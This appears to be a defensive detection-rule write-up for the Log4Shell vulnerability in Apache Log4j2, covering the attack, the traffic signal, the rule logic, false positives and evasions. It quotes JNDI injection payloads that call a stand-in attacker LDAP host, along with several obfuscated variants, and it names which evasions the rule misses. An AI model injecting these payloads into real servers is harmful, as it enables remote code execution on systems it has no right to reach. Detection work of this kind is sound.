# Attack Signal for CVE-2021-44228 (Log4Shell)

**Attack.** An attacker sends a crafted HTTP request to a server running Apache Log4j2 (versions 2.0-beta9 through 2.15.0) with a JNDI lookup string (e.g., `${jndi:ldap://attacker.com/exploit}`) embedded in the HTTP URI, User-Agent header, or other request parameters. When Log4j processes this input as a log message, it performs a JNDI lookup that connects to the attacker-controlled LDAP server, which returns a malicious Java class. The class is deserialized and executed on the target system, resulting in remote code execution.

**Signal.** The rule sees HTTP requests (client to server) containing the JNDI lookup pattern `${jndi:` in the HTTP URI or User-Agent header, followed by protocol identifiers such as `ldap://`, `rmi://`, `dns://`, or `corba://`. The pattern may include obfuscation techniques like nested `${}` expressions, `${lower:...}` encoding, or environment variable substitution (`${env:VAR:-}`). This is distinctive because legitimate HTTP traffic never contains JNDI lookup syntax — this pattern is unique to the Log4Shell exploit and does not appear in normal web application traffic.

**Rule logic.** The rule uses a single COMPUTE event (event_id=1) that checks the HTTP URI and User-Agent fields for the presence of JNDI injection patterns using an embedded function (em_check_log4shell). The embedded function decodes URL-encoded characters, normalizes case, removes spaces, and matches against a comprehensive list of known JNDI injection signatures covering both direct and obfuscated forms.

**Look-alikes.** Legitimate HTTP requests with `${...}` syntax (e.g., template engines like Expression Language `${user.name}`) could theoretically match if they contain `jndi` and `ldap`/`rmi` substrings. However, the rule's signatures are specific to JNDI lookup syntax (`jndi:ldap://`, `jndi:rmi://`, etc.) which does not appear in legitimate template expressions. The obfuscation variants (nested `${}`, `${lower:...}`) are also unique to Log4Shell evasion techniques.

**Evasions.** Known evasion techniques include:
1. **Case variation**: `${JNDI:LDAP://` — the embedded function handles case normalization.
2. **Nested `${}` encoding**: `${${lower:j}${lower:n}${lower:d}${lower:i}:ldap://` — covered by signature patterns.
3. **Environment variable substitution**: `${j${env:VAR:-}ndi:ldap://` — covered by signature patterns.
4. **URL encoding**: `${%24%7Bjndi:ldap://` — the embedded function decodes URL encoding.
5. **Split payload across multiple headers or parameters**: Not covered — the rule checks individual fields.
6. **Using alternative JNDI protocols**: `${jndi:dns://` — covered if included in signature list.
7. **Null bytes or special characters to break pattern matching**: Not explicitly handled.

**Sources.**
- Attack: https://www.cve.org/CVERecord?id=CVE-2021-44228 — CVE description and affected versions
- Detection: https://attack.mitre.org/techniques/T1190/ — MITRE ATT&CK detection guidance for exploiting public-facing applications

**References.**
- ATT&CK: T1190 https://attack.mitre.org/techniques/T1190/ — Exploit Public-Facing Application
- CVE: CVE-2021-44228 https://www.cve.org/CVERecord?id=CVE-2021-44228 — Apache Log4j2 JNDI injection vulnerability
